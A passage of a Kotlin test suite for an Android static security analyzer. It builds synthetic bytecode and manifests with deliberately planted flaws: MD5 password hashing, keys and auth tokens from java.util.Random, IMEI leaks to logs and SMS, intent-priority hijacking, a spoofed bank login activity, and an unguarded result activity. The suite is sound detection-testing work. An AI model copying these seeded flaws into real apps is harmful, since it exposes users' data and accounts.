                    ImmutableMethodImplementation(
                        5, // v0..v2 locals, v3=this, v4=cacheKey
                        listOf(
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 1, 4, 0, 0, 0, 0, strGetBytes),
                            ImmutableInstruction11x(Opcode.MOVE_RESULT_OBJECT, 0),
                            ImmutableInstruction21c(Opcode.CONST_STRING, 1, ImmutableStringReference("MD5")),
                            ImmutableInstruction35c(Opcode.INVOKE_STATIC, 1, 1, 0, 0, 0, 0, mdGetInstance),
                            ImmutableInstruction11x(Opcode.MOVE_RESULT_OBJECT, 1),
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 2, 1, 0, 0, 0, 0, mdDigest),
                            ImmutableInstruction10x(Opcode.RETURN_VOID)
                        ),
                        null, null
                    )
                ),
                // 3a. Positive INSECURE_RANDOM: java.util.Random.nextBytes -> SecretKeySpec
                ImmutableMethod(
                    "Lcom/test/CryptoAuthAct;", "badRandomKey", emptyList(), "V", AccessFlags.PUBLIC.value, null, null,
                    ImmutableMethodImplementation(
                        5,
                        listOf(
                            ImmutableInstruction21s(Opcode.CONST_16, 0, 16),
                            ImmutableInstruction22c(Opcode.NEW_ARRAY, 0, 0, ImmutableTypeReference("[B")),
                            ImmutableInstruction21c(Opcode.NEW_INSTANCE, 1, ImmutableTypeReference("Ljava/util/Random;")),
                            ImmutableInstruction35c(Opcode.INVOKE_DIRECT, 1, 1, 0, 0, 0, 0, randInit),
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 2, 1, 0, 0, 0, 0, randNextBytes),
                            ImmutableInstruction21c(Opcode.NEW_INSTANCE, 2, ImmutableTypeReference("Ljavax/crypto/spec/SecretKeySpec;")),
                            ImmutableInstruction21c(Opcode.CONST_STRING, 3, ImmutableStringReference("AES")),
                            ImmutableInstruction35c(Opcode.INVOKE_DIRECT, 3, 2, 0, 3, 0, 0, sksInit),
                            ImmutableInstruction10x(Opcode.RETURN_VOID)
                        ),
                        null, null
                    )
                ),
                // 3b. Negative INSECURE_RANDOM: SecureRandom.nextBytes -> SecretKeySpec (safe)
                ImmutableMethod(
                    "Lcom/test/CryptoAuthAct;", "safeSecureRandomKey", emptyList(), "V", AccessFlags.PUBLIC.value, null, null,
                    ImmutableMethodImplementation(
                        5,
                        listOf(
                            ImmutableInstruction21s(Opcode.CONST_16, 0, 16),
                            ImmutableInstruction22c(Opcode.NEW_ARRAY, 0, 0, ImmutableTypeReference("[B")),
                            ImmutableInstruction21c(Opcode.NEW_INSTANCE, 1, ImmutableTypeReference("Ljava/security/SecureRandom;")),
                            ImmutableInstruction35c(Opcode.INVOKE_DIRECT, 1, 1, 0, 0, 0, 0, secRandInit),
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 2, 1, 0, 0, 0, 0, secRandNextBytes),
                            ImmutableInstruction21c(Opcode.NEW_INSTANCE, 2, ImmutableTypeReference("Ljavax/crypto/spec/SecretKeySpec;")),
                            ImmutableInstruction21c(Opcode.CONST_STRING, 3, ImmutableStringReference("AES")),
                            ImmutableInstruction35c(Opcode.INVOKE_DIRECT, 3, 2, 0, 3, 0, 0, sksInit),
                            ImmutableInstruction10x(Opcode.RETURN_VOID)
                        ),
                        null, null
                    )
                ),
                // 3c. Positive INSECURE_RANDOM: 1-hop genToken() (Random.nextInt -> charAt -> StringBuilder) -> HTTP Authorization header
                ImmutableMethod(
                    "Lcom/test/CryptoAuthAct;", "genToken", emptyList(), "Ljava/lang/String;", AccessFlags.PRIVATE.value, null, null,
                    ImmutableMethodImplementation(
                        6,
                        listOf(
                            ImmutableInstruction21c(Opcode.NEW_INSTANCE, 0, ImmutableTypeReference("Ljava/util/Random;")),
                            ImmutableInstruction35c(Opcode.INVOKE_DIRECT, 1, 0, 0, 0, 0, 0, randInit),
                            ImmutableInstruction21s(Opcode.CONST_16, 1, 62),
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 2, 0, 1, 0, 0, 0, randNextInt),
                            ImmutableInstruction11x(Opcode.MOVE_RESULT, 1),
                            ImmutableInstruction21c(Opcode.CONST_STRING, 2, ImmutableStringReference("ABC123")),
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 2, 2, 1, 0, 0, 0, charAt),
                            ImmutableInstruction11x(Opcode.MOVE_RESULT, 1),
                            ImmutableInstruction21c(Opcode.NEW_INSTANCE, 3, ImmutableTypeReference("Ljava/lang/StringBuilder;")),
                            ImmutableInstruction35c(Opcode.INVOKE_DIRECT, 1, 3, 0, 0, 0, 0, sbInit),
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 2, 3, 1, 0, 0, 0, sbAppendChar),
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 1, 3, 0, 0, 0, 0, sbToString),
                            ImmutableInstruction11x(Opcode.MOVE_RESULT_OBJECT, 4),
                            ImmutableInstruction11x(Opcode.RETURN_OBJECT, 4)
                        ),
                        null, null
                    )
                ),
                ImmutableMethod(
                    "Lcom/test/CryptoAuthAct;", "sendAuthHeader",
                    listOf(ImmutableMethodParameter("Ljava/net/HttpURLConnection;", null, null)),
                    "V", AccessFlags.PUBLIC.value, null, null,
                    ImmutableMethodImplementation(
                        5, // v0..v2 locals, v3=this, v4=conn
                        listOf(
                            ImmutableInstruction35c(Opcode.INVOKE_DIRECT, 1, 3, 0, 0, 0, 0, genTokenRef),
                            ImmutableInstruction11x(Opcode.MOVE_RESULT_OBJECT, 0),
                            ImmutableInstruction21c(Opcode.CONST_STRING, 1, ImmutableStringReference("Authorization")),
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 3, 4, 1, 0, 0, 0, setRequestProp),
                            ImmutableInstruction10x(Opcode.RETURN_VOID)
                        ),
                        null, null
                    )
                ),
                // 3d. Negative INSECURE_RANDOM: non-auth HTTP header ("X-Request-Id") & SharedPreferences key-name alone are NOT flagged
                ImmutableMethod(
                    "Lcom/test/CryptoAuthAct;", "sendNonAuthHeader",
                    listOf(ImmutableMethodParameter("Ljava/net/HttpURLConnection;", null, null)),
                    "V", AccessFlags.PUBLIC.value, null, null,
                    ImmutableMethodImplementation(
                        5,
                        listOf(
                            ImmutableInstruction35c(Opcode.INVOKE_DIRECT, 1, 3, 0, 0, 0, 0, genTokenRef),
                            ImmutableInstruction11x(Opcode.MOVE_RESULT_OBJECT, 0),
                            ImmutableInstruction21c(Opcode.CONST_STRING, 1, ImmutableStringReference("X-Request-Id")),
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 3, 4, 1, 0, 0, 0, setRequestProp),
                            ImmutableInstruction10x(Opcode.RETURN_VOID)
                        ),
                        null, null
                    )
                ),
                ImmutableMethod(
                    "Lcom/test/CryptoAuthAct;", "savePrefOnly",
                    listOf(ImmutableMethodParameter("Landroid/content/SharedPreferences\$Editor;", null, null)),
                    "V", AccessFlags.PUBLIC.value, null, null,
                    ImmutableMethodImplementation(
                        5,
                        listOf(
                            ImmutableInstruction35c(Opcode.INVOKE_DIRECT, 1, 3, 0, 0, 0, 0, genTokenRef),
                            ImmutableInstruction11x(Opcode.MOVE_RESULT_OBJECT, 0),
                            ImmutableInstruction21c(Opcode.CONST_STRING, 1, ImmutableStringReference("sessionToken")),
                            ImmutableInstruction35c(Opcode.INVOKE_INTERFACE, 3, 4, 1, 0, 0, 0, putString),
                            ImmutableInstruction10x(Opcode.RETURN_VOID)
                        ),
                        null, null
                    )
                )
            )
        )

        val findings = runDeepAnalyzer(buildDexClasses(cryptoAuthCls), passwordViewIds = setOf(0x7f080001))
        assertThat(findings.map { "${it.sourceMethod}:${it.category}" }).containsExactly(
            "weakPwMd5:WEAK_PASSWORD_HASH",
            "badRandomKey:INSECURE_RANDOM",
            "sendAuthHeader:INSECURE_RANDOM"
        )
    }

    @Test
    fun `ReflectionResolver invalidates cached field strings when clinit mutates the field and preserves unmodified fields`() {
        val tmGetDeviceId = ImmutableMethodReference("Landroid/telephony/TelephonyManager;", "getDeviceId", emptyList(), "Ljava/lang/String;")
        val logI = ImmutableMethodReference("Landroid/util/Log;", "i", listOf("Ljava/lang/String;", "Ljava/lang/String;"), "I")
        val fieldS = ImmutableFieldReference("Lcom/test/StaticInitAct;", "s", "Ljava/lang/String;")
        val fieldClean = ImmutableFieldReference("Lcom/test/StaticInitAct;", "clean", "Ljava/lang/String;")
        val fieldV = ImmutableFieldReference("Lcom/test/StaticInitAct;", "v", "Lcom/test/StaticInitAct;")
        val fieldTm = ImmutableFieldReference("Lcom/test/StaticInitAct;", "tm", "Landroid/telephony/TelephonyManager;")
        val mutInit = ImmutableMethodReference("Lcom/test/MutatingClinit;", "<init>", emptyList(), "V")
        val safeInit = ImmutableMethodReference("Lcom/test/SafeClinit;", "<init>", emptyList(), "V")

        val mainCls = ImmutableClassDef(
            "Lcom/test/StaticInitAct;", AccessFlags.PUBLIC.value, "Landroid/app/Activity;", null, null, null,
            listOf(
                ImmutableField("Lcom/test/StaticInitAct;", "s", "Ljava/lang/String;", AccessFlags.PUBLIC.value, null, null, null),
                ImmutableField("Lcom/test/StaticInitAct;", "clean", "Ljava/lang/String;", AccessFlags.PUBLIC.value, null, null, null),
                ImmutableField("Lcom/test/StaticInitAct;", "v", "Lcom/test/StaticInitAct;", AccessFlags.PUBLIC.value or AccessFlags.STATIC.value, null, null, null),
                ImmutableField("Lcom/test/StaticInitAct;", "tm", "Landroid/telephony/TelephonyManager;", AccessFlags.PUBLIC.value or AccessFlags.STATIC.value, null, null, null)
            ),
            listOf(
                // Positive: this.s = ""; new MutatingClinit() (<clinit> writes v.s = imei); Log.i("T", this.s)
                ImmutableMethod(
                    "Lcom/test/StaticInitAct;", "onCreate", emptyList(), "V", AccessFlags.PUBLIC.value, null, null,
                    ImmutableMethodImplementation(
                        4, // v0..v2 locals, v3=this
                        listOf(
                            ImmutableInstruction21c(Opcode.SPUT_OBJECT, 3, fieldV),
                            ImmutableInstruction21c(Opcode.CONST_STRING, 0, ImmutableStringReference("")),
                            ImmutableInstruction22c(Opcode.IPUT_OBJECT, 0, 3, fieldS),
                            ImmutableInstruction21c(Opcode.CONST_STRING, 1, ImmutableStringReference("constant")),
                            ImmutableInstruction22c(Opcode.IPUT_OBJECT, 1, 3, fieldClean),
                            ImmutableInstruction21c(Opcode.NEW_INSTANCE, 2, ImmutableTypeReference("Lcom/test/MutatingClinit;")),
                            ImmutableInstruction35c(Opcode.INVOKE_DIRECT, 1, 2, 0, 0, 0, 0, mutInit),
                            ImmutableInstruction21c(Opcode.NEW_INSTANCE, 2, ImmutableTypeReference("Lcom/test/SafeClinit;")),
                            ImmutableInstruction35c(Opcode.INVOKE_DIRECT, 1, 2, 0, 0, 0, 0, safeInit),
                            ImmutableInstruction22c(Opcode.IGET_OBJECT, 0, 3, fieldS),
                            ImmutableInstruction21c(Opcode.CONST_STRING, 1, ImmutableStringReference("Tag")),
                            ImmutableInstruction35c(Opcode.INVOKE_STATIC, 2, 1, 0, 0, 0, 0, logI),
                            ImmutableInstruction22c(Opcode.IGET_OBJECT, 0, 3, fieldClean),
                            ImmutableInstruction35c(Opcode.INVOKE_STATIC, 2, 1, 0, 0, 0, 0, logI),
                            ImmutableInstruction10x(Opcode.RETURN_VOID)
                        ),
                        null, null
                    )
                )
            )
        )

        val mutatingClinitCls = ImmutableClassDef(
            "Lcom/test/MutatingClinit;", AccessFlags.PUBLIC.value, "Ljava/lang/Object;", null, null, null, null,
            listOf(
                ImmutableMethod(
                    "Lcom/test/MutatingClinit;", "<clinit>", emptyList(), "V",
                    AccessFlags.STATIC.value or AccessFlags.CONSTRUCTOR.value, null, null,
                    ImmutableMethodImplementation(
                        3,
                        listOf(
                            ImmutableInstruction21c(Opcode.SGET_OBJECT, 0, fieldTm),
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 1, 0, 0, 0, 0, 0, tmGetDeviceId),
                            ImmutableInstruction11x(Opcode.MOVE_RESULT_OBJECT, 1),
                            ImmutableInstruction21c(Opcode.SGET_OBJECT, 2, fieldV),
                            ImmutableInstruction22c(Opcode.IPUT_OBJECT, 1, 2, fieldS),
                            ImmutableInstruction10x(Opcode.RETURN_VOID)
                        ),
                        null, null
                    )
                ),
                ImmutableMethod(
                    "Lcom/test/MutatingClinit;", "<init>", emptyList(), "V",
                    AccessFlags.PUBLIC.value or AccessFlags.CONSTRUCTOR.value, null, null,
                    ImmutableMethodImplementation(1, listOf(ImmutableInstruction10x(Opcode.RETURN_VOID)), null, null)
                )
            )
        )

        val safeClinitCls = ImmutableClassDef(
            "Lcom/test/SafeClinit;", AccessFlags.PUBLIC.value, "Ljava/lang/Object;", null, null, null, null,
            listOf(
                ImmutableMethod(
                    "Lcom/test/SafeClinit;", "<clinit>", emptyList(), "V",
                    AccessFlags.STATIC.value or AccessFlags.CONSTRUCTOR.value, null, null,
                    ImmutableMethodImplementation(1, listOf(ImmutableInstruction10x(Opcode.RETURN_VOID)), null, null)
                ),
                ImmutableMethod(
                    "Lcom/test/SafeClinit;", "<init>", emptyList(), "V",
                    AccessFlags.PUBLIC.value or AccessFlags.CONSTRUCTOR.value, null, null,
                    ImmutableMethodImplementation(1, listOf(ImmutableInstruction10x(Opcode.RETURN_VOID)), null, null)
                )
            )
        )

        val dexClasses = buildDexClasses(mainCls, mutatingClinitCls, safeClinitCls)
        val hierarchy = dexClasses.values.associate { it.type to (it.superclass ?: "Ljava/lang/Object;") }
        val engine = InterproceduralTaintEngine(hierarchy, dexClasses)
        val onCreateMethod = dexClasses.getValue("Lcom/test/StaticInitAct;").methods.first { it.name == "onCreate" }
        val ctx = engine.getMethodContext(onCreateMethod)!!
        // At index 11 (Log.i("Tag", this.s)), v0 must NOT be resolved to "" because MutatingClinit.<clinit> mutated s
        assertThat(ctx.resolvedStrings[11]?.get(0)).isNull()
        // At index 13 (Log.i("Tag", this.clean)), v0 MUST remain "constant" because neither <clinit> touched clean
        assertThat(ctx.resolvedStrings[13]?.get(0)).isEqualTo("constant")

        val findings = runDeepAnalyzer(dexClasses)
        assertThat(findings.filter { it.category == "SENSITIVE_DATA_LEAK" }).hasSize(1)
    }

    @Test
    fun `tainted NEW_ARRAY length into explicit ArrayIndexOutOfBoundsException catch handler triggers CDG leak while constant array and generic Exception catch stay clean`() {
        val tmGetDeviceId = ImmutableMethodReference("Landroid/telephony/TelephonyManager;", "getDeviceId", emptyList(), "Ljava/lang/String;")
        val parseInt = ImmutableMethodReference("Ljava/lang/Integer;", "parseInt", listOf("Ljava/lang/String;"), "I")
        val smsDefault = ImmutableMethodReference("Landroid/telephony/SmsManager;", "getDefault", emptyList(), "Landroid/telephony/SmsManager;")
        val smsSend = ImmutableMethodReference(
            "Landroid/telephony/SmsManager;", "sendTextMessage",
            listOf("Ljava/lang/String;", "Ljava/lang/String;", "Ljava/lang/String;", "Landroid/app/PendingIntent;", "Landroid/app/PendingIntent;"),
            "V"
        )
        val logE = ImmutableMethodReference("Landroid/util/Log;", "e", listOf("Ljava/lang/String;", "Ljava/lang/String;"), "I")

        // Helper to build a method with a try block wrapping an APUT_OBJECT at a known code-unit offset
        fun buildBoundsTestMethod(
            name: String,
            useTaintedLen: Boolean,
            catchType: String,
            useSmsSink: Boolean
        ): ImmutableMethod {
            val insns = mutableListOf<ImmutableInstruction>()
            // regs: v0..v5 locals, v6=this, v7=tm (Parameter)
            if (useTaintedLen) {
                insns += ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 1, 7, 0, 0, 0, 0, tmGetDeviceId) // 3
                insns += ImmutableInstruction11x(Opcode.MOVE_RESULT_OBJECT, 0)                            // 1
                insns += ImmutableInstruction35c(Opcode.INVOKE_STATIC, 1, 0, 0, 0, 0, 0, parseInt)        // 3
                insns += ImmutableInstruction11x(Opcode.MOVE_RESULT, 1)                                   // 1
            } else {
                insns += ImmutableInstruction11n(Opcode.CONST_4, 1, 2)                                    // 1
            }
            insns += ImmutableInstruction22c(Opcode.NEW_ARRAY, 0, 1, ImmutableTypeReference("[Ljava/lang/String;")) // 2
            val tryStartCu = insns.sumOf { it.codeUnits }
            insns += ImmutableInstruction21s(Opcode.CONST_16, 2, 42)                                      // 2
            insns += ImmutableInstruction21c(Opcode.CONST_STRING, 3, ImmutableStringReference("val"))     // 2
            insns += ImmutableInstruction23x(Opcode.APUT_OBJECT, 3, 0, 2)                                 // 2
            val tryEndCu = insns.sumOf { it.codeUnits }
            insns += ImmutableInstruction10x(Opcode.RETURN_VOID)                                          // 1
            val handlerCu = insns.sumOf { it.codeUnits }
            insns += ImmutableInstruction11x(Opcode.MOVE_EXCEPTION, 0)                                    // 1
            if (useSmsSink) {
                insns += ImmutableInstruction35c(Opcode.INVOKE_STATIC, 0, 0, 0, 0, 0, 0, smsDefault)      // 3
                insns += ImmutableInstruction11x(Opcode.MOVE_RESULT_OBJECT, 0)                            // 1
                insns += ImmutableInstruction21c(Opcode.CONST_STRING, 1, ImmutableStringReference("1234"))// 2
                insns += ImmutableInstruction11n(Opcode.CONST_4, 2, 0)                                    // 1
                insns += ImmutableInstruction21c(Opcode.CONST_STRING, 3, ImmutableStringReference("Hi"))  // 2
                insns += ImmutableInstruction3rc(Opcode.INVOKE_VIRTUAL_RANGE, 0, 6, smsSend)              // 3 (v0..v5)
            } else {
                insns += ImmutableInstruction21c(Opcode.CONST_STRING, 1, ImmutableStringReference("Tag")) // 2
                insns += ImmutableInstruction21c(Opcode.CONST_STRING, 2, ImmutableStringReference("err")) // 2
                insns += ImmutableInstruction35c(Opcode.INVOKE_STATIC, 2, 1, 2, 0, 0, 0, logE)            // 3
            }
            insns += ImmutableInstruction10x(Opcode.RETURN_VOID)                                          // 1

            return ImmutableMethod(
                "Lcom/test/BoundsAct;", name,
                listOf(ImmutableMethodParameter("Landroid/telephony/TelephonyManager;", null, null)),
                "V", AccessFlags.PUBLIC.value, null, null,
                ImmutableMethodImplementation(
                    8,
                    insns,
                    listOf(
                        ImmutableTryBlock(
                            tryStartCu,
                            tryEndCu - tryStartCu,
                            listOf(ImmutableExceptionHandler(catchType, handlerCu))
                        )
                    ),
                    null
                )
            )
        }

        val boundsCls = ImmutableClassDef(
            "Lcom/test/BoundsAct;", AccessFlags.PUBLIC.value, "Landroid/app/Activity;", null, null, null, null,
            listOf(
                buildBoundsTestMethod("taintedArrayOobSms", useTaintedLen = true, catchType = "Ljava/lang/ArrayIndexOutOfBoundsException;", useSmsSink = true),
                buildBoundsTestMethod("constArrayOobSms", useTaintedLen = false, catchType = "Ljava/lang/ArrayIndexOutOfBoundsException;", useSmsSink = true),
                buildBoundsTestMethod("taintedArrayGenericCatchLog", useTaintedLen = true, catchType = "Ljava/lang/Exception;", useSmsSink = false)
            )
        )

        val findings = runDeepAnalyzer(buildDexClasses(boundsCls))
        assertThat(findings.map { "${it.sourceMethod}:${it.category}" }).containsExactly(
            "taintedArrayOobSms:SENSITIVE_DATA_LEAK"
        )
    }

    @Test
    fun `cross-app IMPLICIT_INTENT_HIJACKING and structural StrandHogg dedup enforce exact Android priority and component-ownership semantics`() {
        val sec = SecurityAnalyzer()
        val action = "com.victim.action.EDIT_IMAGE"

        fun makeManifest(
            pkg: String,
            actName: String,
            exported: Boolean,
            priority: Int,
            sharedUserId: String? = null,
            taskAffinity: String? = null,
            hasExplicitAff: Boolean = false
        ) = ManifestAnalysis(
            packageName = pkg,
            activities = listOf(
                ExportedComponent(
                    name = actName,
                    isExported = exported,
                    permission = null,
                    intentFilters = listOf(
                        IntentFilterInfo(
                            actions = listOf(action),
                            categories = listOf("android.intent.category.DEFAULT"),
                            dataSchemes = emptyList(),
                            dataAuthorities = emptyList(),
                            dataPaths = emptyList(),
                            mimeTypes = emptyList(),
                            priority = priority
                        )
                    ),
                    taskAffinity = taskAffinity,
                    hasExplicitTaskAffinity = hasExplicitAff
                )
            ),
            services = emptyList(),
            receivers = emptyList(),
            providers = emptyList(),
            customPermissions = emptyList(),
            sharedUserId = sharedUserId
        )

        fun emptyDexFor(
            pkg: String,
            outgoing: List<OutgoingIntentInfo> = emptyList(),
            cpUris: List<ContentProviderInfo> = emptyList()
        ) = DexAnalysis(
            packageName = pkg,
            contentProviderUris = cpUris,
            intentExtras = emptyList(),
            fileProviderPaths = emptyList(),
            rawContentUriStrings = emptyList(),
            outgoingIntents = outgoing
        )

        val victimDex = emptyDexFor(
            "com.victim.app",
            outgoing = listOf(
                OutgoingIntentInfo(
                    sourceClass = "Lcom/victim/app/MainActivity;",
                    sourceMethod = "launchEditor",
                    launchMethod = "startActivity",
                    targetPackage = null,
                    targetComponent = null,
                    action = action
                )
            )
        )
        val emptyDex = emptyDexFor("com.attacker.app")

        // 1a. Higher priority (1000 > 5) across different UIDs -> IMPLICIT_INTENT_HIJACKING on both apps
        val victimLowPrio = makeManifest("com.victim.app", "com.victim.app.EditorActivity", exported = false, priority = 5)
        val attackerHighPrio = makeManifest("com.attacker.app", "com.attacker.app.MalEditor", exported = true, priority = 1000)
        val victimSummary = CrossAppSummary.fromAnalysis(victimLowPrio, "Victim", victimDex)
        val attackerSummary = CrossAppSummary.fromAnalysis(attackerHighPrio, "Attacker", emptyDex)

        val inbound = sec.analyzeCrossApp(victimLowPrio, victimDex, listOf(attackerSummary))
        assertThat(inbound.warnings.map { it.category }).containsExactly("IMPLICIT_INTENT_HIJACKING")
        val outbound = sec.analyzeCrossApp(attackerHighPrio, emptyDex, listOf(victimSummary))
        assertThat(outbound.warnings.map { it.category }).containsExactly("IMPLICIT_INTENT_HIJACKING")

        // 1b. Equal priority (1000 == 1000) -> CLEAN (Android shows chooser)
        val victimEqualPrio = makeManifest("com.victim.app", "com.victim.app.EditorActivity", exported = false, priority = 1000)
        val equalRes = sec.analyzeCrossApp(victimEqualPrio, victimDex, listOf(attackerSummary))
        assertThat(equalRes.warnings).isEmpty()

        // 1c. Same sharedUserId -> CLEAN
        val victimShared = makeManifest("com.victim.app", "com.victim.app.EditorActivity", exported = false, priority = 5, sharedUserId = "com.shared.uid")
        val partnerShared = makeManifest("com.partner.app", "com.partner.app.PartnerEditor", exported = true, priority = 1000, sharedUserId = "com.shared.uid")
        val sharedRes = sec.analyzeCrossApp(
            victimShared,
            victimDex,
            listOf(CrossAppSummary.fromAnalysis(partnerShared, "Partner", emptyDex))
        )
        assertThat(sharedRes.warnings).isEmpty()

        // 2a. Structural StrandHogg dedup: two apps bundling the exact same third-party SDK Activity class -> CLEAN
        val sdkClass = "org.arbitrary.thirdparty.sdk.TrampolineActivity"
        val sdkAff = "org.arbitrary.thirdparty.sdk"
        val appA = makeManifest("com.app.alpha", sdkClass, exported = true, priority = 0, taskAffinity = sdkAff, hasExplicitAff = true)
        val appB = makeManifest("com.app.beta", sdkClass, exported = true, priority = 0, taskAffinity = sdkAff, hasExplicitAff = true)
        val sdkCross = sec.analyzeCrossApp(appA, emptyDex, listOf(CrossAppSummary.fromAnalysis(appB, "Beta", emptyDex)))
        assertThat(sdkCross.warnings).isEmpty()

        // 2b. Attacker spoofing victim's own Activity class name & taskAffinity -> STILL FLAGGED!
        val bankVictim = makeManifest("com.bank.app", "com.bank.app.LoginActivity", exported = true, priority = 0)
        val phishSpoof = makeManifest(
            "com.evil.phish", "com.bank.app.LoginActivity",
            exported = true, priority = 0, taskAffinity = "com.bank.app", hasExplicitAff = true
        )
        val spoofCross = sec.analyzeCrossApp(
            bankVictim,
            emptyDex,
            listOf(CrossAppSummary.fromAnalysis(phishSpoof, "Phish", emptyDex))
        )
        assertThat(spoofCross.warnings.map { it.category }).containsExactly("TASK_AFFINITY_HIJACKING")
    }

    @Test
    fun `UNPROTECTED_RESULT_ACTIVITY detects unguarded custom-action setResult Activity and ignores permission or caller-checked variants`() {
        val intentInit = ImmutableMethodReference("Landroid/content/Intent;", "<init>", emptyList(), "V")
        val putExtra = ImmutableMethodReference(
            "Landroid/content/Intent;", "putExtra",
            listOf("Ljava/lang/String;", "Ljava/lang/String;"), "Landroid/content/Intent;"
        )
        val setResult = ImmutableMethodReference("Landroid/app/Activity;", "setResult", listOf("I", "Landroid/content/Intent;"), "V")
        val getCallingPkg = ImmutableMethodReference("Landroid/app/Activity;", "getCallingPackage", emptyList(), "Ljava/lang/String;")

        fun makeResultActivityClass(smaliType: String, callGetCallingPkg: Boolean, resultCode: Int, populateExtra: Boolean) =
            ImmutableClassDef(
                smaliType, AccessFlags.PUBLIC.value, "Landroid/app/Activity;", null, null, null, null,
                listOf(
                    ImmutableMethod(
                        smaliType, "onResume", emptyList(), "V", AccessFlags.PROTECTED.value, null, null,
                        ImmutableMethodImplementation(
                            5, // v0..v3 locals, v4=this
                            buildList {
                                if (callGetCallingPkg) {
                                    add(ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 1, 4, 0, 0, 0, 0, getCallingPkg))
                                    add(ImmutableInstruction11x(Opcode.MOVE_RESULT_OBJECT, 3))
                                }
                                add(ImmutableInstruction21c(Opcode.NEW_INSTANCE, 0, ImmutableTypeReference("Landroid/content/Intent;")))
                                add(ImmutableInstruction35c(Opcode.INVOKE_DIRECT, 1, 0, 0, 0, 0, 0, intentInit))
                                if (populateExtra) {
                                    add(ImmutableInstruction21c(Opcode.CONST_STRING, 1, ImmutableStringReference("secret")))
                                    add(ImmutableInstruction21c(Opcode.CONST_STRING, 2, ImmutableStringReference("token123")))
                                    add(ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 3, 0, 1, 2, 0, 0, putExtra))
                                }
                                add(ImmutableInstruction11n(Opcode.CONST_4, 1, resultCode))
                                add(ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 3, 4, 1, 0, 0, 0, setResult))
                                add(ImmutableInstruction10x(Opcode.RETURN_VOID))
                            },
                            null, null
                        )
                    )
                )
            )

        val classes = buildDexClasses(
            makeResultActivityClass("Lcom/test/OpenResultAct;", callGetCallingPkg = false, resultCode = 1, populateExtra = true),
            makeResultActivityClass("Lcom/test/PermGuardedAct;", callGetCallingPkg = false, resultCode = 1, populateExtra = true),
            makeResultActivityClass("Lcom/test/CallerCheckedAct;", callGetCallingPkg = true, resultCode = 1, populateExtra = true),
            makeResultActivityClass("Lcom/test/CanceledAct;", callGetCallingPkg = false, resultCode = 0, populateExtra = true),
            makeResultActivityClass("Lcom/test/EmptyIntentAct;", callGetCallingPkg = false, resultCode = 1, populateExtra = false)
        )
        val hierarchy = classes.values.associate { it.type to (it.superclass ?: "Ljava/lang/Object;") }
        val engine = InterproceduralTaintEngine(hierarchy, classes)
        val accessAnalyzer = ComponentAccessAnalyzer(engine)

        fun actComp(name: String, action: String, perm: String? = null) = ExportedComponent(
            name = name,
            isExported = true,
            permission = perm,
            intentFilters = listOf(
                IntentFilterInfo(listOf(action), listOf("android.intent.category.DEFAULT"), emptyList(), emptyList(), emptyList(), emptyList())
            )
        )

        val manifest = ManifestAnalysis(
            packageName = "com.test",
            activities = listOf(
                actComp("com.test.OpenResultAct", "com.test.ACT_OPEN"),
                actComp("com.test.PermGuardedAct", "com.test.ACT_PERM", perm = "com.test.PERM_SIG"),
                actComp("com.test.CallerCheckedAct", "com.test.ACT_CALLER"),
                actComp("com.test.CanceledAct", "com.test.ACT_CANCEL"),
                actComp("com.test.EmptyIntentAct", "com.test.ACT_EMPTY")
            ),
            services = emptyList(),
            receivers = emptyList(),
            providers = emptyList(),
            customPermissions = listOf("com.test.PERM_SIG"),
            customPermissionProtectionLevels = mapOf("com.test.PERM_SIG" to "signature")
        )
        val dex = DexAnalysis(
            packageName = "com.test",
            contentProviderUris = emptyList(),
            intentExtras = emptyList(),
            fileProviderPaths = emptyList(),
            rawContentUriStrings = emptyList(),
            outgoingIntents = listOf("com.test.ACT_OPEN", "com.test.ACT_PERM", "com.test.ACT_CALLER", "com.test.ACT_CANCEL", "com.test.ACT_EMPTY").map { act ->
                OutgoingIntentInfo("Lcom/test/Caller;", "launch", "startActivityForResult", action = act)
            }
        )
        val profiles = manifest.activities.mapNotNull { a ->
            accessAnalyzer.analyzeActivityResult(a, manifest)?.let { a.name to it }
        }.toMap()
        val warnings = SecurityAnalyzer().analyze(
            manifest = manifest,
            dex = dex,
            dexPatterns = emptyList(),
            activityResultProfiles = profiles
        )
        assertThat(warnings.map { "${it.componentName}:${it.category}" }).containsExactly(
            "com.test.OpenResultAct:UNPROTECTED_RESULT_ACTIVITY"
        )
    }

    @Test
    fun `Android PatternMatcher path-permission coverage validates literal, prefix, simple-glob, and call semantics`() {
        val permName = "com.test.PERM_PRIVATE"
        val manifest = ManifestAnalysis(
            packageName = "com.test",
            activities = emptyList(),
            services = emptyList(),
            receivers = emptyList(),
            providers = emptyList(),
            customPermissions = listOf(permName),
            customPermissionProtectionLevels = mapOf(permName to "dangerous")
        )
        fun providerWith(pathPerms: List<PathPermissionInfo>) = ProviderComponent(
            name = "com.test.UserProvider",
            authority = "com.test.provider",
            isExported = true,
            permission = null,
            readPermission = null,
            writePermission = null,
            grantUriPermissions = false,
            pathPermissions = pathPerms
        )
        val uriPaths = setOf("/user", "/user/#", "/user/*")

        // 1. pathPrefix="/user" covers /user, /user/#, /user/* for read, NOT for write if writePermission is null, and NEVER for call()
        val prefixReadOnly = providerWith(listOf(PathPermissionInfo("/user", "prefix", readPermission = permName, writePermission = null)))
        assertThat(ComponentAccessAnalyzer.evaluatePathPermissionCoverage(prefixReadOnly, "query", manifest, uriPaths).isFullyCovered).isTrue()
        assertThat(ComponentAccessAnalyzer.evaluatePathPermissionCoverage(prefixReadOnly, "insert", manifest, uriPaths).isFullyCovered).isFalse()
        assertThat(ComponentAccessAnalyzer.evaluatePathPermissionCoverage(prefixReadOnly, "call", manifest, uriPaths).isFullyCovered).isFalse()

        // 2. pathPattern simple-glob "/user.*" covers all three; "/user/.*" leaves "/user" uncovered
